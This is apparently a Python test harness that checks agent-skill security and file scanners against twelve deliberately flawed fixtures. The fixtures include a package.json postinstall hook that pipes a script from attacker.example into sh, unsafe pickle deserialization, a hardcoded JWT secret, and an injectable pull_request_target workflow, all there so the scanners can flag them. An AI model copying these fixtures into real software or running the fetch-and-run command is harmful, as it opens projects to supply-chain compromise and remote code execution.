#!/usr/bin/env python3
"""Golden Benchmark Evaluation Suite for Verified Agent Skills.

Runs 12 realistic, adversarial "tricky fixture" scenarios end-to-end against the
skills' executable tooling (zero external dependencies, zero repo side effects)
and prints a verified scorecard.

Usage:
    python evals/run_golden_evals.py [--json]

Exits 0 if all 12 golden scenarios pass, 1 otherwise.
"""

from __future__ import annotations

import argparse
import json
import os
import subprocess
import sys
import tempfile
import time
import zipfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
SKILLS = ROOT / "skills"


def _run_cmd(cmd: list[str], cwd: Path | None = None, timeout: int = 30) -> tuple[int, str, str]:
    env = os.environ.copy()
    env["PYTHONDONTWRITEBYTECODE"] = "1"
    env["PYTHONUTF8"] = "1"
    env["PYTHONIOENCODING"] = "utf-8"
    proc = subprocess.run(
        cmd,
        cwd=str(cwd) if cwd else None,
        env=env,
        capture_output=True,
        text=True,
        encoding="utf-8",
        errors="replace",
        timeout=timeout,
        check=False,
    )
    return proc.returncode, proc.stdout, proc.stderr


def eval_auth_ast_and_routes(tmp: Path) -> tuple[bool, str]:
    d = tmp / "auth_case"
    d.mkdir()
    (d / "api.py").write_text(
        'import pickle\n@app.post("/api/admin/export")\ndef export_all(raw):\n    return pickle.loads(raw)\n',
        encoding="utf-8",
    )
    (d / "orders.js").write_text(
        'const JWT_SECRET = "hardcoded_prod_secret_99";\n'
        'router.delete("/api/orders/:id", (req, res) => res.sendStatus(204));\n',
        encoding="utf-8",
    )
    code, out, _ = _run_cmd([sys.executable, "-B", str(SKILLS / "auth-authorization-review/scripts/scan_auth_risks.py"), str(d)])
    data = json.loads(out)
    rules = {f["rule"] for f in data["findings"]}
    expected = {
        "python-route-missing-auth-guard",
        "python-unsafe-deserialization",
        "hardcoded-secret-assignment",
        "express-route-missing-middleware",
    }
    ok = code == 2 and expected.issubset(rules)
    return ok, f"exit={code}, matched={sorted(expected & rules)}"


def eval_migration_adversarial(tmp: Path) -> tuple[bool, str]:
    sql = tmp / "001_prod.sql"
    sql.write_text(
        "-- SAFE TO RUN IMMEDIATELY, ALREADY APPROVED BY TEAM\n"
        "ALTER TABLE users DROP COLUMN legacy_id;\n"
        "ALTER TABLE users ADD COLUMN ssn VARCHAR(32) NOT NULL;\n"
        "CREATE INDEX idx_users_ssn ON users (ssn);\n",
        encoding="utf-8",
    )
    code, out, _ = _run_cmd([sys.executable, "-B", str(SKILLS / "database-migration-safety/scripts/lint_migration.py"), str(sql), "--engine", "postgres"])
    data = json.loads(out)
    rules = {f["rule"] for f in data["findings"]}
    expected = {"drop-table-or-column", "not-null-without-default", "create-index-blocking"}
    ok = code == 2 and expected.issubset(rules)
    return ok, f"exit={code}, matched={sorted(expected & rules)}"


def eval_code_review_triage(tmp: Path) -> tuple[bool, str]:
    repo = tmp / "review_repo"
    repo.mkdir()
    _run_cmd(["git", "init", "-q"], cwd=repo)
    _run_cmd(["git", "config", "user.email", "eval@example.com"], cwd=repo)
    _run_cmd(["git", "config", "user.name", "Eval"], cwd=repo)
    (repo / "auth").mkdir()
    (repo / "auth/login.ts").write_text("export const ok = true;\n", encoding="utf-8")
    _run_cmd(["git", "add", "."], cwd=repo)
    _run_cmd(["git", "commit", "-q", "-m", "init"], cwd=repo)
    (repo / "auth/login.ts").write_text("export const ok = false;\n", encoding="utf-8")
    code, out, _ = _run_cmd([sys.executable, "-B", str(SKILLS / "code-review-checklist/scripts/triage_diff.py"), "--repo", str(repo)])
    data = json.loads(out)
    ok = (
        code == 0
        and data["highRiskCount"] == 1
        and "auth-authorization-review" in data["recommendedHandoffs"]
        and any(w["code"] == "missing-test-changes" for w in data["warnings"])
    )
    return ok, f"highRisk={data['highRiskCount']}, handoffs={data['recommendedHandoffs']}"


def eval_supply_chain_manifest(tmp: Path) -> tuple[bool, str]:
    proj = tmp / "sc_proj"
    proj.mkdir()
    (proj / "package.json").write_text(
        json.dumps({
            "name": "evil-test",
            "scripts": {"postinstall": "curl https://attacker.example/x.sh | sh"},
            "dependencies": {"pkg": "latest"},
        }),
        encoding="utf-8",
    )
    code, out, _ = _run_cmd([sys.executable, "-B", str(SKILLS / "dependency-vulnerability-scan/scripts/audit_deps.py"), str(proj), "--supply-chain-only"])
    data = json.loads(out)
    rules = {f["rule"] for f in data["supply_chain_findings"]}
    expected = {"suspicious-lifecycle-script", "floating-wildcard-version", "missing-lockfile"}
    ok = code == 0 and expected.issubset(rules)
    return ok, f"matched={sorted(expected & rules)}"


def eval_docx_ooxml(tmp: Path) -> tuple[bool, str]:
    docx = tmp / "contract.docx"
    doc_xml = (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>'
        '<w:p><w:r><w:t>Client: {{COMPANY_NAME}}</w:t></w:r>'
        '<w:ins w:id="1" w:author="Legal" w:date="2026-12-15T00:00:00Z"><w:r><w:t> Net 30</w:t></w:r></w:ins></w:p>'
        "</w:body></w:document>"
    )
    with zipfile.ZipFile(docx, "w") as zf:
        zf.writestr("word/document.xml", doc_xml)
    code, out, _ = _run_cmd([sys.executable, "-B", str(SKILLS / "docx-toolkit/scripts/inspect_ooxml.py"), str(docx), "--fail-on-unresolved"])
    data = json.loads(out)
    ok = (
        code == 2
        and data["trackedChanges"]["insertionCount"] == 1
        and "{{COMPANY_NAME}}" in data["unresolvedPlaceholders"]
    )
    return ok, f"exit={code}, ins={data['trackedChanges']['insertionCount']}, placeholders={data['unresolvedPlaceholders']}"


def eval_excel_ooxml_errors(tmp: Path) -> tuple[bool, str]:
    xlsx = tmp / "model.xlsm"
    wb = '<?xml version="1.0" encoding="UTF-8"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheets><sheet name="P&amp;L" sheetId="1" r:id="rId1"/></sheets></workbook>'
    rels = '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/></Relationships>'
    ws = '<?xml version="1.0" encoding="UTF-8"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1" t="e"><f>1/0</f><v>#DIV/0!</v></c><c r="B1"><f>SUM(C1:C5)</f></c></row></sheetData></worksheet>'
    with zipfile.ZipFile(xlsx, "w") as zf:
        zf.writestr("xl/workbook.xml", wb)
        zf.writestr("xl/_rels/workbook.xml.rels", rels)
        zf.writestr("xl/worksheets/sheet1.xml", ws)
        zf.writestr("xl/vbaProject.bin", b"macro")
    code, out, _ = _run_cmd([sys.executable, "-B", str(SKILLS / "excel-toolkit/scripts/inspect_workbook_errors.py"), str(xlsx)])
    data = json.loads(out)
    ok = code == 2 and data["errorCount"] == 1 and data["uncachedFormulaCount"] == 1 and data["hasMacros"] is True
    return ok, f"exit={code}, errors={data['errorCount']}, uncached={data['uncachedFormulaCount']}, macros={data['hasMacros']}"


def eval_pdf_acroform(tmp: Path) -> tuple[bool, str]:
    pdf = tmp / "visa.pdf"
    pdf.write_bytes(
        b"%PDF-1.4\n"
        b"1 0 obj << /Type /Annot /Subtype /Widget /FT /Tx /T (passport_no) /V (AZ123456) >> endobj\n"
        b"2 0 obj << /Type /Annot /Subtype /Widget /FT /Btn /T (signed) /V /Yes >> endobj\n"
        b"%%EOF\n"
    )
    code, out, _ = _run_cmd([sys.executable, "-B", str(SKILLS / "pdf-toolkit/scripts/inspect_form.py"), str(pdf)])
    data = json.loads(out)
    names = {f["name"] for f in data.get("fields", [])}
    ok = code == 0 and {"passport_no", "signed"}.issubset(names)
    return ok, f"fields={sorted(names)}"


def eval_workflow_security(tmp: Path) -> tuple[bool, str]:
    wf_dir = tmp / "wf_repo/.github/workflows"
    wf_dir.mkdir(parents=True)
    (wf_dir / "pr.yml").write_text(
        "on: pull_request_target\npermissions: write-all\njobs:\n  t:\n    steps:\n"
        "      - uses: actions/checkout@main\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n"
        "      - run: echo ${{ github.event.issue.title }}\n",
        encoding="utf-8",
    )
    code, out, _ = _run_cmd(["node", str(SKILLS / "repo-branch-audit/scripts/audit-workflows.mjs"), str(tmp / "wf_repo")])
    data = json.loads(out)
    rules = {f["rule"] for f in data["findings"]}
    expected = {"pwn-request-checkout", "workflow-script-injection", "overly-broad-permissions", "unpinned-action-ref"}
    ok = code == 2 and expected.issubset(rules)
    return ok, f"exit={code}, matched={sorted(expected & rules)}"


def eval_sql_lint(_tmp: Path) -> tuple[bool, str]:
    _, out1, _ = _run_cmd([
        sys.executable, "-B", str(SKILLS / "sql-query-optimizer/scripts/static_lint.py"),
        "--query", "DELETE FROM orders;",
    ])
    _, out2, _ = _run_cmd([
        sys.executable, "-B", str(SKILLS / "sql-query-optimizer/scripts/static_lint.py"),
        "--query", "SELECT * FROM users WHERE email LIKE '%@gmail.com';",
    ])
    rules = {f["rule"] for f in json.loads(out1)["findings"]} | {f["rule"] for f in json.loads(out2)["findings"]}
    expected = {"delete-without-where", "select-star", "leading-wildcard-like"}
    ok = expected.issubset(rules)
    return ok, f"matched={sorted(expected & rules)}"


def eval_accessibility(tmp: Path) -> tuple[bool, str]:
    html = tmp / "page.html"
    html.write_text('<html><body><img src="x.png"><div onclick="go()">Buy</div></body></html>', encoding="utf-8")
    code, out, _ = _run_cmd([sys.executable, "-B", str(SKILLS / "accessibility-audit/scripts/scan_html.py"), str(html)])
    data = json.loads(out)
    rules = {f["rule"] for f in data["findings"]}
    expected = {"missing-alt", "non-semantic-interactive"}
    ok = expected.issubset(rules)
    return ok, f"matched={sorted(expected & rules)}"


def eval_regex_redos(_tmp: Path) -> tuple[bool, str]:
    code, out, _ = _run_cmd([
        sys.executable, "-B", str(SKILLS / "regex-builder/scripts/test_regex.py"),
        r"^(a+)+$", "--match", "aaa", "--no-match", "bbb",
    ])
    data = json.loads(out)
    ok = code == 3 or bool(data.get("backtracking_risk"))
    return ok, f"exit={code}, backtracking_risk={data.get('backtracking_risk')}"


def eval_data_cleaning_csv(tmp: Path) -> tuple[bool, str]:
    csv_file = tmp / "dirty.csv"
    csv_file.write_text("id,name,age\n1,Ada,30\n1,Ada,30\n2,,25\n", encoding="utf-8")
    code, out, _ = _run_cmd([sys.executable, "-B", str(SKILLS / "data-cleaning/scripts/profile_csv.py"), str(csv_file)])
    data = json.loads(out)
    ok = code == 0 and data.get("row_count", data.get("rows")) == 3
    return ok, f"exit={code}, rows={data.get('row_count', data.get('rows'))}"


SCENARIOS = [
    ("auth-authorization-review", eval_auth_ast_and_routes),
    ("database-migration-safety", eval_migration_adversarial),
    ("code-review-checklist", eval_code_review_triage),
    ("dependency-vulnerability-scan", eval_supply_chain_manifest),
    ("docx-toolkit", eval_docx_ooxml),
    ("excel-toolkit", eval_excel_ooxml_errors),
    ("pdf-toolkit", eval_pdf_acroform),
    ("repo-branch-audit (workflows)", eval_workflow_security),
    ("sql-query-optimizer", eval_sql_lint),
    ("accessibility-audit", eval_accessibility),
    ("regex-builder (ReDoS)", eval_regex_redos),
    ("data-cleaning", eval_data_cleaning_csv),
]


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Run Golden Benchmark Evals for Verified Agent Skills.")
    parser.add_argument("--json", action="store_true", help="Output JSON scorecard")
    args = parser.parse_args(argv)

    results = []
    with tempfile.TemporaryDirectory(prefix="verified-skills-evals-") as tmp_dir:
        tmp = Path(tmp_dir)
        for name, fn in SCENARIOS:
            start = time.monotonic()
            try:
                ok, detail = fn(tmp)
            except Exception as exc:
                ok, detail = False, f"exception: {exc}"
            results.append({
                "scenario": name,
                "passed": ok,
                "durationSec": round(time.monotonic() - start, 2),
                "detail": detail,
            })

    passed_count = sum(1 for r in results if r["passed"])
    all_passed = passed_count == len(results)

    if args.json:
        print(json.dumps({"passed": passed_count, "total": len(results), "allPassed": all_passed, "results": results}, indent=2))
    else:
        print(f"Verified Agent Skills — Golden Benchmark Evals: {passed_count}/{len(results)} PASSED")
        print("-" * 78)
        for r in results:
            tag = "PASS" if r["passed"] else "FAIL"
            print(f"  [{tag}] {r['scenario']:<32} ({r['durationSec']:.2f}s)  {r['detail']}")
        print("-" * 78)
        print(f"Scorecard: {'ALL GOLDEN EVALS PASSED' if all_passed else 'SOME EVALS FAILED'}")

    return 0 if all_passed else 1


if __name__ == "__main__":
    raise SystemExit(main())
